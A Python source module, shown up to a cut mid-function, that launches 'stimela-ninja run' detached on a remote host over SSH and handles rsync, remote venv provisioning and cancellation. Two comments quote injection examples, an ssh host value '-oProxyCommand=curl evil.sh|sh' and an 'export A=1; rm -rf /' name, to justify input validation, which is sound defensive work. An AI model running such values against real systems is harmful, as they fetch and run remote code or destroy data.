"""Launch a `stimela-ninja run` invocation detached on a remote host over SSH.

This is a *sibling* of `shinobi.offload.slurm` (see that module's
docstring for the general "compile/hand-off, detach, poll by handle"
shape): a `stimela-ninja run TARGET --remote user@host:/path` doesn't compile
anything -- it rsyncs the target file plus its cab dependencies to the
remote host, launches a plain `stimela-ninja run` there detached, and writes back
enough state for `stimela-ninja status` to poll it later. No cluster scheduler
involved, just SSH.

Detaching over SSH without leaving a zombie session or losing the real
pid is a known-fiddly corner, so it's worth spelling out the mechanism
`launch_remote` uses:

    setsid env -u POSIXLY_CORRECT bash -c ': shinobi-launch=<launch_id>; <listener>; trap <note it> TERM; (<setup>; exec -- <cmd>); echo "$? <launch_id>[ signalled]" > <exit_file>' </dev/null ><log_file> 2>&1 &
    echo $!

- `ssh host <cmd>` runs non-interactively, so the remote shell never
  turns job control on -- a `&`-backgrounded process is never made a
  process-group leader. That means a bare `setsid` (no `-f`/`--fork`)
  execs in place instead of forking, so the pid captured via `$!` is the
  *actual* long-lived pid of the detached process, not a pid that's about
  to disappear when a fork-parent exits.
- All three standard streams are redirected away from the ssh channel
  *before* anything runs, so the ssh connection can close as soon as the
  remote shell returns `$!` -- it isn't left waiting on any fd the
  background process still holds open.
- The `(...); echo ... > <exit_file>` wrapping (inside the same
  backgrounded subshell) is what lets `status_ssh` report real
  success/failure rather than just alive/dead. `stimela-ninja run TARGET
  --remote ...` never validates the target's inputs locally (see
  `cli.py`'s `run()` -- `--remote` deliberately skips `_resolve_target`,
  since the whole point is running on a host that may have dependencies
  the local machine doesn't), so a bad-input run must surface its failure
  through the handle, not just look "FINISHED". The record names the launch
  it belongs to, so a wrong or stale exit file is not taken for this run's,
  and says whether the run was signalled first, so every later `cancel_ssh`
  reports what the first one did.
- `: shinobi-launch=<launch_id>` does nothing but put the launch id at the
  front of the wrapper's argv, which is how `cancel_ssh` recognises the
  process.
- `cancel_ssh` never signals a process id: between checking one and
  signalling it, the process could exit and the number be reused. It writes
  a request to the pipe the wrapper holds open, through the same `/proc`
  directory it checked, which stops working when that process exits. The
  `<listener>` at the other end sends SIGTERM to its own process group, which
  is the run's and cannot be any other. It ends when the wrapper does.
- The TERM trap keeps the wrapper alive through that signal to write the
  record. It must not be `trap '' TERM`: an ignored signal stays ignored
  across `exec`, and `<cmd>` would never see the cancel. A *caught* one is
  reset to its default in the subshell, and `exec` leaves no second shell
  there.

The cab-dependency scan (`find_cab_deps`) is deliberately best-effort: it
statically walks the target file's AST for `load_file(...)` calls whose
argument is a `Path(__file__).parent / "..." ` -style expression, and
follows cult-cargo `_include:` chains from there. It cannot see
dependencies read by arbitrary orchestration code (a `StepRef`/
`@shinobi.step` function that opens some other local file itself) --
`stimela-ninja run --remote`'s `--include` option is the escape hatch for those.
"""

from __future__ import annotations

import ast
import re
import shlex
import subprocess
import time
import uuid
import warnings
from dataclasses import dataclass, field, replace
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

import yaml

from shinobi.exceptions import BackendError
from shinobi.offload import remote_venv as rv
from shinobi.offload.remote_venv import VENV_OFF, resolve_venv_mode
from shinobi.offload.tracking import REQUESTED, CancelResult, is_launch_id, new_launch_id


@dataclass
class RemoteSpec:
    """A parsed `user@host:/path` (or `host:/path`) remote target.

    Attributes:
        host: The host part (optionally including `user@`).
        path: The remote filesystem path.
    """

    host: str
    path: str


# A `[user@]hostname` we are willing to hand to ssh/rsync as a bare argv
# element. Deliberately strict, and deliberately anchored so it cannot start
# with `-`: `subprocess.run(["ssh", host, ...])` passes `host` positionally,
# so a "host" like `-oProxyCommand=curl evil.sh|sh` would be read by ssh as
# an *option* and execute. The same argument applies to rsync's
# `host:path` destination. Config-sourced rather than attacker-sourced in
# the normal case, but the check is free and the failure mode is not.
_SAFE_HOST = re.compile(r"^[A-Za-z0-9_][A-Za-z0-9._-]*(@[A-Za-z0-9_][A-Za-z0-9._:-]*)?$")

# An environment variable name `launch_remote` is willing to `export`. Values
# are quoted and so need no such check; a name is not quotable -- `export
# 'A B'=x` is a syntax error and `export A=1; rm -rf /` is not.
_ENV_NAME = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*$")

# The `launch_remote` wrapper a handle was launched under, recorded as its
# `wrapper_version`. Bump it when `cancel_command` would no longer recognise
# or correctly stop a run launched under an earlier one.
WRAPPER_VERSION = 1

# The wrapper's file descriptor for cancel requests, and the process reading
# them. That one ignores SIGTERM because it is in the group it signals.
_CANCEL_FD = 9
_LISTENER = f"exec {_CANCEL_FD}> >(trap '' TERM; while read -r request; do [ \"$request\" = cancel ] && kill -s TERM 0; done)"

# What `cancel_command` prints. Matched against whole lines, because a login
# profile may print lines of its own around it.
_CANCEL_MARK = "shinobi-cancel:"
_CANCEL_LINE = re.compile(
    rf"{_CANCEL_MARK} (?:(STOPPED|FINISHED) ([0-9]{{1,3}})|(REQUESTED|GONE|ORPHANED|UNSUPPORTED|UNHEARD|MISMATCH (?:owner|argv|leader|trap)|(?:REQUESTED )?(?:CONFLICT|MISRECORD)))"
)

_CANCEL_PID = re.compile(r"[1-9][0-9]{0,9}")
MAX_CANCEL_WAIT = 3600


def parse_remote(spec: str) -> RemoteSpec:
    """Parse 'user@host:/path' (or 'host:/path') into a RemoteSpec.

    Raises:
        ValueError: If `spec` isn't in `[user@]host:/path` form, or the host
            part isn't a plain `[user@]hostname` (see `_SAFE_HOST`).
    """
    if ":" not in spec:
        raise ValueError(f"--remote must be 'user@host:/path' (or 'host:/path'), got {spec!r}")
    host, path = spec.split(":", 1)
    if not host or not path:
        raise ValueError(f"--remote must be 'user@host:/path' (or 'host:/path'), got {spec!r}")
    if not _SAFE_HOST.match(host):
        raise ValueError(
            f"--remote host {host!r} is not a plain [user@]hostname -- ssh and rsync take it "
            "as a positional argument, so anything option-shaped (a leading '-') or otherwise "
            "exotic is refused rather than passed through"
        )
    return RemoteSpec(host=host, path=path)


# ---------------------------------------------------------------------------
# Static cab-dependency scan
# ---------------------------------------------------------------------------


def _eval_path_expr(node: ast.expr, env: dict[str, ast.expr], pyfile: Path) -> Path | str | None:
    """Best-effort static evaluation of a `Path(__file__).parent / "x" /
    "y.yml"`-style expression (plus plain string literals and Name lookups
    into `env`, the module's own statically-evaluable assignments). Returns
    None if the expression isn't one of the shapes this understands.
    """
    if isinstance(node, ast.Constant) and isinstance(node.value, str):
        return node.value
    if isinstance(node, ast.Name):
        if node.id == "__file__":
            return pyfile
        if node.id in env:
            return _eval_path_expr(env[node.id], env, pyfile)
        return None
    if isinstance(node, ast.Attribute) and node.attr == "parent":
        base = _eval_path_expr(node.value, env, pyfile)
        return base.parent if isinstance(base, Path) else None
    if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Div):
        left = _eval_path_expr(node.left, env, pyfile)
        right = _eval_path_expr(node.right, env, pyfile)
        if isinstance(left, Path) and isinstance(right, str):
            return left / right
        return None
    if isinstance(node, ast.Call) and isinstance(node.func, ast.Name) and node.func.id == "Path":
        if len(node.args) != 1:
            return None
        inner = _eval_path_expr(node.args[0], env, pyfile)
        return Path(inner) if inner is not None else None
    return None


def _collect_env(tree: ast.Module) -> dict[str, ast.expr]:
    """Module-level `Name = <expr>` assignments, kept as raw AST nodes so
    `_eval_path_expr` can evaluate them lazily (and against each other).
    """
    env: dict[str, ast.expr] = {}
    for stmt in tree.body:
        if isinstance(stmt, ast.Assign) and len(stmt.targets) == 1 and isinstance(stmt.targets[0], ast.Name):
            env[stmt.targets[0].id] = stmt.value
    return env


def _find_load_file_calls(tree: ast.Module) -> list[ast.Call]:
    calls = []
    for node in ast.walk(tree):
        if not isinstance(node, ast.Call):
            continue
        func = node.func
        name = func.id if isinstance(func, ast.Name) else func.attr if isinstance(func, ast.Attribute) else None
        if name == "load_file":
            calls.append(node)
    return calls


def _find_include_entries(node: Any) -> list[Any]:
    """Every `_include:` entry found anywhere in a nested dict/list --
    cult-cargo's own convention lets `_include` appear at the top level
    *or* nested under `inputs:`/`outputs:` (real `cubical.yml`/
    `quartical.yml` do this; see `cultcargo.py`'s own module docstring), so
    a top-level-only scan silently misses those dependencies. Deliberately
    not `_modelgen.resolve_directive`: that resolves-and-merges each
    entry's content (needing an `entry_to_dict` callback that would have to
    already know how to load every entry kind, package-scoped ones
    included); this only needs to know *where* `_include` appears, to list
    dependency files -- not what they resolve to.
    """
    entries: list[Any] = []
    if isinstance(node, list):
        for item in node:
            entries.extend(_find_include_entries(item))
        return entries
    if not isinstance(node, dict):
        return entries
    for key, value in node.items():
        if key == "_include":
            entries.extend(value if isinstance(value, list) else [value])
        else:
            entries.extend(_find_include_entries(value))
    return entries


def _include_deps(yaml_path: Path, warnings: list[str]) -> list[Path]:
    """Follow cult-cargo `_include:` the same way
    `shinobi.loaders.yaml_cab._load_raw` resolves it (relative to the
    including file, and wherever `_include` appears in the document -- not
    just at the top level), returning every included file path found (not
    the merged content -- we only need the file list to sync).
    """
    try:
        data = yaml.safe_load(yaml_path.read_text()) or {}
    except OSError as exc:
        warnings.append(f"could not read {yaml_path} to follow its _include chain: {exc}")
        return []
    deps = []
    for inc in _find_include_entries(data):
        if not isinstance(inc, str):
            # package-scoped `{(pkg): [...]}` form -- resolves into an
            # installed package, assumed already present remotely, same
            # as cultcargo._load_raw's own warn-and-skip.
            continue
        inc_path = (yaml_path.parent / inc).resolve()
        deps.append(inc_path)
        deps.extend(_include_deps(inc_path, warnings))
    return deps


def find_cab_deps(pyfile: Path) -> tuple[list[Path], list[str]]:
    """Statically scan `pyfile` for `load_file(...)` calls (matching both
    `shinobi.loaders.yaml_cab.load_file` and
    `shinobi.loaders.stimela_classic.load_file` -- same name, harmless to
    treat alike) and resolve the cab file(s) each one loads, including
    cult-cargo `_include:` chains. Returns (dep_paths, warnings); an
    unresolvable call produces a warning rather than raising, since this
    is a best-effort scan, not a full static analyzer.
    """
    tree = ast.parse(pyfile.read_text(), filename=str(pyfile))
    env = _collect_env(tree)

    deps: list[Path] = []
    warnings: list[str] = []
    for call in _find_load_file_calls(tree):
        if len(call.args) != 1:
            warnings.append(f"{pyfile}:{call.lineno}: load_file() call has an unexpected argument shape, skipping")
            continue
        resolved = _eval_path_expr(call.args[0], env, pyfile)
        if not isinstance(resolved, (Path, str)):
            warnings.append(f"{pyfile}:{call.lineno}: could not statically resolve this load_file() argument")
            continue
        dep = Path(resolved).resolve()
        if not dep.is_file():
            warnings.append(f"{pyfile}:{call.lineno}: resolved load_file() path {dep} does not exist locally")
            continue
        deps.append(dep)
        if dep.suffix in (".yml", ".yaml"):
            deps.extend(_include_deps(dep, warnings))

    # de-dupe, preserve order
    seen: set[Path] = set()
    unique_deps = []
    for d in deps:
        if d not in seen:
            seen.add(d)
            unique_deps.append(d)
    return unique_deps, warnings


# ---------------------------------------------------------------------------
# Sync + launch + status
# ---------------------------------------------------------------------------


def _ssh(host: str, command: str) -> subprocess.CompletedProcess:
    """Run `command` on `host` as a single remote shell invocation.

    OpenSSH concatenates all trailing argv elements with a plain space
    into one string before handing it to the remote login shell -- so
    `["ssh", host, "bash", "-lc", command]` does *not* make `command` the
    single argument to `-lc`; the remote shell instead sees `-lc`'s
    argument as just `command`'s first word, and everything else
    (including `command`'s own contents) becomes stray positional
    parameters. Passing exactly one trailing argument, itself already a
    complete `bash -lc '...'` string, sidesteps that join entirely -- with
    nothing else to join it with, ssh can't corrupt the quoting.
    """
    full = f"bash -lc {shlex.quote(command)}"
    # `--` ends ssh's own option parsing, so `host` can only ever be read as
    # the destination. `parse_remote` already refuses an option-shaped host;
    # this is the second, free layer.
    return subprocess.run(["ssh", "--", host, full], capture_output=True, text=True)


def sync_to_remote(base_dir: Path, rel_paths: list[Path], remote: RemoteSpec) -> None:
    """rsync `rel_paths` (each relative to `base_dir`) onto
    `remote.host:remote.path`, preserving their relative layout via
    `rsync -R`/`--relative`. Creates the remote directory first.
    """
    mkdir = _ssh(remote.host, f"mkdir -p {shlex.quote(remote.path)}")
    if mkdir.returncode != 0:
        raise BackendError(f"could not create {remote.path} on {remote.host}: {mkdir.stderr.strip()}")

    dest = f"{remote.host}:{remote.path}/"
    proc = subprocess.run(
        ["rsync", "-az", "-R", *[str(p) for p in rel_paths], dest],
        cwd=base_dir,
        capture_output=True,
        text=True,
    )
    if proc.returncode != 0:
        raise BackendError(f"rsync to {dest} failed: {proc.stderr.strip()}")


@dataclass
class RemoteHandle:
    """A reference to a detached, remotely-running (or completed) recipe.

    Attributes:
        host: The remote host the recipe is running on.
        path: The remote working directory the recipe runs in.
        pid: Process ID of the remote launcher process.
        log_file: Remote path to the combined stdout/stderr log.
        exit_file: Remote path to the file the process writes its exit
            code to on completion.
        launched_at: Unix time the launch was issued, with sub-second
            precision so two launches in one second still order correctly.
        launch_id: UUID of this hand-off, also embedded (first eight
            characters) in the log and exit filenames. It identifies the
            launch only; it is not the remote run's dispatch run id.
        wrapper_version: The `WRAPPER_VERSION` the run was launched under,
            or 0 for one that cannot be cancelled.
    """

    host: str
    path: str
    pid: str
    log_file: str
    exit_file: str
    # Unix time of the launch, recorded so `stimela-ninja runs` can show how long
    # a run has been going without inferring it from a filename or from
    # the handle file's mtime (both of which it still falls back to, for
    # handles written before this field existed). A float, not the whole
    # seconds in the filename: `stimela-ninja logs <name>` picks the newest launch
    # by this, and two launches in one second must not tie.
    launched_at: float = 0.0
    # Trailing and defaulted so an existing caller constructing one without
    # it, positionally or by keyword, keeps working.
    launch_id: str = ""
    # 0 is a run whose wrapper `cancel_ssh` cannot identify.
    wrapper_version: int = 0


@dataclass
class ResolvedVenv:
    """What `resolve_remote_venv` decided, and what it wants said about it.

    Attributes:
        path: The provisioned environment to activate, or None to leave the
            legacy `venv/`/`.venv/` search to do its job alone.
        provisioned: True only when this call built it. False both for an
            environment that was already there and for a fallback.
        notes: Lines for the caller to put on stderr. Returned rather than
            printed so this stays callable from something that is not a CLI,
            and so tests can assert on the reasoning rather than on capture.
    """

    path: str | None = None
    provisioned: bool = False
    notes: list[str] = field(default_factory=list)


def _no_uv_message(host: str) -> str:
    """Only reachable when uv is absent *and* cannot be bootstrapped."""
    return (
        f"--venv sync needs uv on {host}, and there is neither a uv on PATH nor a working "
        "`python3 -m venv` to install one with. On Debian/Ubuntu the stdlib venv module ships "
        "without its bundled wheels -- `apt install python3-venv` -- otherwise install uv itself "
        "on the remote and try again."
    )


def resolve_remote_venv(remote: RemoteSpec, mode: str, source: rv.EnvSource | None) -> ResolvedVenv:
    """Decide which environment a launch under `remote` should activate,
    provisioning one if `mode` is `sync` and none exists.

    `source` is a `remote_venv.EnvSource` or None. None is the ordinary
    state -- most recipes are not in a repository with a lock -- and under
    `use` it simply means the legacy search runs unchanged, at no extra ssh
    cost. Under `sync` it is a refusal: there is nothing to provision *from*.

    The order of ssh round-trips is forced by `env_id` containing the remote
    platform: the probe has to come first, because the sentinel's path is not
    known until it has. §4.2 of the design says the probe happens "in the
    same round-trip that tests the sentinel", which is not achievable -- the
    address depends on the answer. Two round-trips for `use` with a lock,
    none without one.

    Raises:
        BackendError: Under `sync`, for every way provisioning can fail to
            produce an environment matching the requested inputs. Invariant 7:
            a `sync` that cannot provision fails the launch rather than
            quietly launching into something else.

    `use` never raises. That is not politeness -- `use` is the *default*, and
    a lock is discovered by walking up from the target, so almost every
    `--remote` launch from inside any uv project now takes this path whether
    or not its author has heard of provisioning. Acquiring a new way to fail
    there would be a regression dressed as a feature, so every remote-caused
    failure under `use` becomes a note and the legacy search runs as it
    always did. Invariant 7 is scoped to `sync` for exactly this reason.
    """
    if mode == rv.VENV_OFF:
        return ResolvedVenv()
    if source is None:
        if mode == rv.VENV_SYNC:
            raise BackendError(
                "--venv sync needs a lock to provision from, and none was found. Pass --venv-lock "
                "path/to/uv.lock, or run from a repository with a uv.lock and pyproject.toml above the target."
            )
        return ResolvedVenv()

    if mode == rv.VENV_SYNC:
        return _resolve(remote, mode, source)
    try:
        return _resolve(remote, mode, source)
    except (BackendError, ValueError) as exc:
        return ResolvedVenv(notes=[f"falling back to the legacy venv search: {exc}"])


def _resolve(remote: RemoteSpec, mode: str, source: rv.EnvSource) -> ResolvedVenv:
    probe_proc = _ssh(remote.host, rv.PROBE_COMMAND)
    if probe_proc.returncode != 0:
        raise BackendError(f"could not probe {remote.host}: {probe_proc.stderr.strip()}")
    try:
        probe = rv.parse_probe(probe_proc.stdout)
    except ValueError as exc:
        raise BackendError(f"could not read {remote.host}'s platform: {exc}") from None

    if mode == rv.VENV_SYNC and probe.uv_version is None and not probe.can_bootstrap_uv:
        raise BackendError(_no_uv_message(remote.host))

    # Every path from here on -- staging, the published `final`, a
    # bootstrapped uv, the venv `launch_remote` later activates -- is built
    # by string-joining onto this one, and some of them are used by a script
    # that has `cd`ed first. A relative path would then be resolved a second
    # time against the new cwd; see `remote_venv.absolute_remote_path` for
    # what that looks like when it happens. Fixed once, at the only point
    # where the answer is known.
    remote = replace(remote, path=rv.absolute_remote_path(remote.path, probe.cwd))

    lock_bytes, pyproject_bytes = source.read()
    inputs = rv.EnvInputs(
        lock=lock_bytes,
        pyproject=pyproject_bytes,
        extras=(),
        groups=(),
        python_request="",
        mode=source.mode,
        platform=probe.platform,
    )
    env_id = rv.env_id(inputs)
    final = rv.venv_dir(remote.path, env_id)

    read = _read_remote_sentinel(remote, final)
    if read.status is rv.SentinelStatus.PRESENT and rv.platform_matches(read.sentinel, probe.platform):
        return ResolvedVenv(path=final, notes=[f"using the provisioned environment at {final}"])

    # Anything at that path we did not write -- a newer client's sentinel, or
    # one whose triple disagrees with the host that is about to run. Both mean
    # "someone else owns this", and neither is something to build over.
    if read.status is rv.SentinelStatus.FOREIGN or read.status is rv.SentinelStatus.PRESENT:
        detail = read.detail or f"its platform_triple is {read.sentinel.platform_triple!r}, this host is {probe.platform}"
        if mode == rv.VENV_SYNC:
            raise BackendError(f"refusing to provision over {final}: {detail}. Remove it by hand if it is stale.")
        return ResolvedVenv(notes=[f"ignoring {final}: {detail}"])

    if mode == rv.VENV_USE:
        return ResolvedVenv(notes=[f"nothing provisioned for {source.describe()} ({env_id}); use --venv sync to build it"])

    return _provision(remote, source, inputs, env_id, final, probe)


def _read_remote_sentinel(remote: RemoteSpec, final: str) -> rv.SentinelRead:
    proc = _ssh(remote.host, rv.read_sentinel_command(f"{final}/{rv.SENTINEL_NAME}"))
    # A non-zero exit here is the ssh transport failing, not a missing file --
    # `read_sentinel_command` swallows that case deliberately.
    if proc.returncode != 0:
        raise BackendError(f"could not read {final}/{rv.SENTINEL_NAME} on {remote.host}: {proc.stderr.strip()}")
    return rv.read_sentinel(proc.stdout)


def _provision(remote: RemoteSpec, source: rv.EnvSource, inputs: rv.EnvInputs, env_id: str, final: str, probe: rv.RemoteProbe) -> ResolvedVenv:
    """Build the environment `inputs` describes, and publish it as `final`.

    The staging directory is removed on every exit path, including the ones
    that raise -- a failed provision that leaves half a venv behind is disk
    nobody will ever identify, since a `.partial-<token>` name says nothing
    about what it was going to be.
    """
    staging = rv.staging_dir(remote.path, uuid.uuid4().hex[:12])
    notes = [f"provisioning {final} -- {source.describe()}"]
    try:
        rel_paths = source.rel_paths()
        if rel_paths:
            # Reuses the target-file sync path wholesale: it creates the
            # destination, preserves relative layout, and has been the one
            # rsync invocation in this module for long enough to be trusted.
            sync_to_remote(source.project_dir, rel_paths, RemoteSpec(host=remote.host, path=staging))
        else:
            # A specs-only provision copies nothing, so the staging directory
            # still has to be made -- `sync_to_remote` is what would normally
            # have done it.
            mkdir = _ssh(remote.host, f"mkdir -p {shlex.quote(staging)}")
            if mkdir.returncode != 0:
                raise BackendError(f"could not create {staging} on {remote.host}: {mkdir.stderr.strip()}")

        uv, uv_version = "uv", probe.uv_version
        if probe.uv_version is None:
            notes.append(f"no uv on {remote.host}; installing one from the index for this provision")
            boot = _ssh(remote.host, rv.bootstrap_uv_command(staging))
            if boot.returncode != 0:
                raise BackendError(f"could not bootstrap uv on {remote.host}:\n{boot.stderr.strip()}")
            uv = rv.bootstrapped_uv(staging)
            uv_version = rv.parse_uv_version(boot.stdout)

        build = _ssh(remote.host, rv.provision_command(staging, source.mode, source.specs, uv))
        if build.returncode != 0:
            raise BackendError(f"provisioning {final} on {remote.host} failed:\n{build.stderr.strip()}")

        report = rv.parse_provision_output(build.stdout)
        notes.extend(_divergence_notes(source, report))
        sentinel = rv.Sentinel(
            env_id=env_id,
            lock_sha256=rv.sha256_hex(inputs.lock),
            pyproject_sha256=rv.sha256_hex(inputs.pyproject),
            extras=inputs.extras,
            groups=inputs.groups,
            python_request=inputs.python_request,
            mode=inputs.mode,
            platform_triple=str(inputs.platform),
            venv_digest=report.venv_digest,
            venv_python=report.venv_python,
            created=datetime.now(timezone.utc).isoformat(),
            uv_version=uv_version,
        )
        publish = _ssh(remote.host, rv.publish_command(staging, final, sentinel.to_json()))
        if publish.returncode != 0:
            raise BackendError(f"publishing {final} on {remote.host} failed:\n{publish.stderr.strip()}")

        if rv.COLLIDED in publish.stdout:
            return _adopt_after_collision(remote, final, notes)
        notes.append(f"provisioned {final}")
        return ResolvedVenv(path=final, provisioned=True, notes=notes)
    finally:
        _ssh(remote.host, rv.cleanup_command(staging))


def _divergence_notes(source: rv.EnvSource, report: rv.ProvisionReport) -> list[str]:
    """Say whether the environment just built matches the local realisation
    of the same lock (§4.6).

    The comparison is against `<project_dir>/.venv` -- the venv `uv sync`
    would build from *this* lock on *this* machine -- and not against
    whatever venv ninja happens to be running in. Those are usually
    different environments built from different locks, so comparing them
    would report a mismatch on every single provision and teach the operator
    to ignore the message.

    Even so this is an observation, never a check. Two things make a
    legitimate mismatch, and the note names both rather than picking one:
    the platforms genuinely differ (which is the point -- the same version
    list can sit on different compiled C-extensions, which is why a venv step
    is reported *unpinned*), or the local `.venv` has simply not been
    re-synced since the lock moved. Neither is a reason to refuse a launch.

    Silence is the common case and is correct: no local `.venv`, or a remote
    that could not describe itself, means there is nothing to compare, and
    the remote digest is recorded in the sentinel alone. Where someone is
    provisioning remotely precisely *because* their laptop cannot build the
    environment, that is every time.
    """
    from shinobi.backends.venv import venv_digest

    if report.venv_digest is None:
        return ["the remote did not report a distribution list, so no digest was recorded"]
    if source.project_dir is None:
        # Packages named on the command line have no project directory, so
        # there is no local realisation of the same declaration to compare
        # against. The remote digest is recorded alone.
        return []
    local_venv = source.project_dir / ".venv"
    if not (local_venv / "bin" / "python").exists():
        return []
    local = venv_digest(local_venv)
    if local is None or local == report.venv_digest:
        return []
    note = (
        f"the provisioned environment differs from {local_venv} (remote {report.venv_digest[:12]}, "
        f"local {local[:12]}) -- expected across platforms, and also what a local .venv that predates "
        "the lock looks like. Informational: this is a version-parity digest, not a pin."
    )
    return [note]


def _adopt_after_collision(remote: RemoteSpec, final: str, notes: list[str]) -> ResolvedVenv:
    """Someone else got to `final` first, or something is sitting there.

    A concurrent launch winning the rename is the good case and needs no
    apology: its environment was built from the same inputs, which is what
    `env_id` means. The other case -- a directory with no readable sentinel --
    is a provision that died between `mkdir` and completion, and it is
    refused rather than cleared: that path may equally be an environment
    someone built by hand, and deleting it unasked is not this tool's
    decision to make.
    """
    read = _read_remote_sentinel(remote, final)
    if read.status is rv.SentinelStatus.PRESENT:
        notes.append(f"another launch published {final} first; adopting it")
        return ResolvedVenv(path=final, notes=notes)
    raise BackendError(
        f"{final} exists on {remote.host} but holds no usable sentinel ({read.detail}), so it cannot be "
        "adopted and will not be overwritten -- a previous provision may have died part-way, or it may be "
        "an environment built by hand. Remove it if it is stale, then re-run."
    )


def _venv_activation(remote_path: str, resolved: str | None = None) -> str:
    """The shell fragment that activates a venv under `remote_path`, if any.

    `resolved` is a provisioned environment's absolute path (see
    `resolve_remote_venv`). It becomes the *first* branch, ahead of the two
    legacy ones, so a `sync` that just built an environment activates that
    one and a `use` that found a matching sentinel prefers it to whatever
    `venv/` someone left lying around. It is still a branch rather than an
    unconditional `source`: between resolving it and running this, the only
    thing that could have removed it is someone deleting it by hand, and the
    honest response to that is the same not-found message every other shape
    gets.

    An `if`/`elif` chain rather than `A && B || C && D`, which is what this
    used to be and which parses as `((A && B) || C) && D`. Two consequences,
    both wrong: with both directories present it sourced *both*, `.venv` last,
    contradicting the documented `venv/`-first order; and with only `venv/`
    present it ran `source .venv/...` regardless, putting "No such file or
    directory" into the log of a run that was fine. Exactly one branch runs
    here.

    The `else` matters as much as the ordering. `--venv` defaults to `use`,
    so a remote with no venv at all used to source nothing and say nothing,
    leaving `stimela-ninja run` to resolve against whatever the login shell's PATH
    happened to hold -- a difference that shows up as a confusing failure much
    later, if at all.

    No parens anywhere: `source` inside a `(...)` subshell would change only
    that subshell's PATH, discarded the instant it exits and long before
    `stimela-ninja run` sees it. `if`/`then`/`fi` does not fork, so it satisfies that
    as readily as the chain it replaced.
    """
    first = ""
    tried = "venv/, .venv/"
    if resolved:
        activate = shlex.quote(f"{resolved}/bin/activate")
        first = f"if [ -f {activate} ]; then . {activate}; el"
        tried = f"{resolved}, {tried}"
    # The path is allowed to contain ordinary filesystem punctuation, including
    # quotes and shell metacharacters. Quote the complete diagnostic as one
    # shell word rather than interpolating the path inside hand-written quotes.
    not_found = f"stimela-ninja: no venv found under {remote_path} (tried {tried}) -- running against the login shell PATH"
    return f"{first}if [ -f venv/bin/activate ]; then . venv/bin/activate; elif [ -f .venv/bin/activate ]; then . .venv/bin/activate; else echo {shlex.quote(not_found)} >&2; fi; "


def _launch_token(launch_id: str) -> str:
    """How the detached wrapper's `bash -c` text starts. `cancel_command`
    stops only a process whose argv starts with it.
    """
    return f": shinobi-launch={launch_id}; "


def launch_remote(
    remote: RemoteSpec,
    remote_target: str,
    argv: list[str],
    *,
    venv: str | None = None,
    venv_path: str | None = None,
    add_venv: bool | None = None,
    launcher: list[str] | None = None,
    env: dict[str, str] | None = None,
    launch_id: str | None = None,
) -> RemoteHandle:
    """Launch `stimela-ninja run <remote_target> <argv...>` detached on
    `remote.host`, under `remote.path`. See the module docstring for the
    detach mechanism. Returns a `RemoteHandle` for later `status_ssh`
    polling.

    `venv` is what to do about the remote Python environment:
    `remote_venv.VENV_USE` (the default) activates one under `remote.path`,
    `VENV_OFF` sources nothing. It replaces the boolean `add_venv`, which is
    still accepted as a deprecated alias -- caracal's own `--remote` wrapper
    passes it (`caracal/remote.py`), so removing it here would break a
    downstream release rather than deprecate one. `resolve_venv_mode`
    reconciles the two and refuses a pair that disagrees; a
    `DeprecationWarning` is raised when the old spelling is used.

    `venv_path` is a provisioned environment to prefer over the legacy
    `venv/`/`.venv/` search -- `ResolvedVenv.path` from `resolve_remote_venv`,
    which is where `--venv sync` does its work. This function deliberately
    does not call that itself: it builds a command and runs it, whereas
    provisioning copies files and creates directories, and a caller that
    wants one without the other (caracal's wrapper, every test below) should
    not have to opt out of side effects. `venv_path` with `venv="off"` is
    accepted and ignored -- `off` means source nothing, and it means it
    whatever else was passed.

    `launcher` is the argv prefix the target is handed to; `None` defaults to
    `["stimela-ninja", "run"]`, while an explicitly empty prefix is rejected. A
    downstream CLI that builds shinobi recipes of its own -- caracal, whose
    targets are pipeline YAML rather than
    `file.py:name` -- passes its own entry point here instead of
    reimplementing the detach: the quoting in `_ssh`, the absolute
    log/exit redirects, and `_venv_activation`'s branch order are each
    load-bearing and have each been a bug, so a second copy of them is a
    second place to fix. It is `shlex.join`ed like any other argv, so a
    multi-word launcher stays one word per element. It is `exec`ed, so its
    first element must be an executable, not a shell builtin, function or
    `NAME=value` assignment (use `env` for that). For `cancel_ssh` to stop
    its work, it must tear that work down on SIGTERM.

    The log and exit filenames follow the launcher's first element, so a
    caracal run leaves `caracal-run-<ts>-<id8>.log` beside a `stimela-ninja run`'s
    `stimela-ninja-run-<ts>-<id8>.log` rather than overwriting it. `RemoteHandle`
    carries both names, so `status_ssh` needs no convention of its own.

    `launch_id` is the UUID of this hand-off (`tracking.new_launch_id`);
    one is minted when it is None, and anything but a canonical UUID is
    refused before the host is contacted. Its first eight characters
    follow the timestamp in the log and exit filenames, so two launches in
    the same second never share a file. The returned handle carries it.

    `env` is exported into the detached shell *after* the venv activation,
    so it wins over anything the venv's own `activate` sets. A remote run
    otherwise inherits only what the login shell gives it, which is the
    wrong environment more often than it sounds: the case this was added
    for is a host whose profile points `APPTAINER_CACHEDIR`/`TMPDIR` at a
    filesystem that has since filled up, where every containerised step
    dies in SIF creation with "no space left on device" and no amount of
    per-run configuration can reach it. Values are `shlex.quote`d; names
    are checked against `_ENV_NAME` rather than trusted, since they land
    in an `export` and a malformed one would otherwise be a shell
    injection rather than an error.
    """
    venv_mode, deprecation = resolve_venv_mode(venv, add_venv)
    if deprecation:
        warnings.warn(deprecation, DeprecationWarning, stacklevel=2)

    launcher = ["stimela-ninja", "run"] if launcher is None else list(launcher)
    if not launcher or not isinstance(launcher[0], str) or not launcher[0].strip():
        raise ValueError("launcher must be a non-empty argv prefix")

    if launch_id is None:
        launch_id = new_launch_id()
    elif not is_launch_id(launch_id):
        raise ValueError(f"launch_id must be a canonical lowercase UUID, got {launch_id!r}")

    launched_at = time.time()
    stem = f"{Path(launcher[0]).name}-run-{int(launched_at)}-{launch_id[:8]}"
    log_file = f"{stem}.log"
    exit_file = f"{stem}.exit"
    # Absolute, not just cd-relative: the outer `>log_path`/`>exit_path`
    # redirects are opened by the shell that runs *before* `inner`'s own
    # `cd remote.path`, so a bare filename would land wherever the SSH
    # login shell's cwd happens to be (its home directory), not
    # remote.path.
    log_path = f"{remote.path.rstrip('/')}/{log_file}"
    exit_path = f"{remote.path.rstrip('/')}/{exit_file}"

    venv_snippet = "" if venv_mode == VENV_OFF else _venv_activation(remote.path, venv_path)

    env_snippet = ""
    for name, value in (env or {}).items():
        if not _ENV_NAME.match(name):
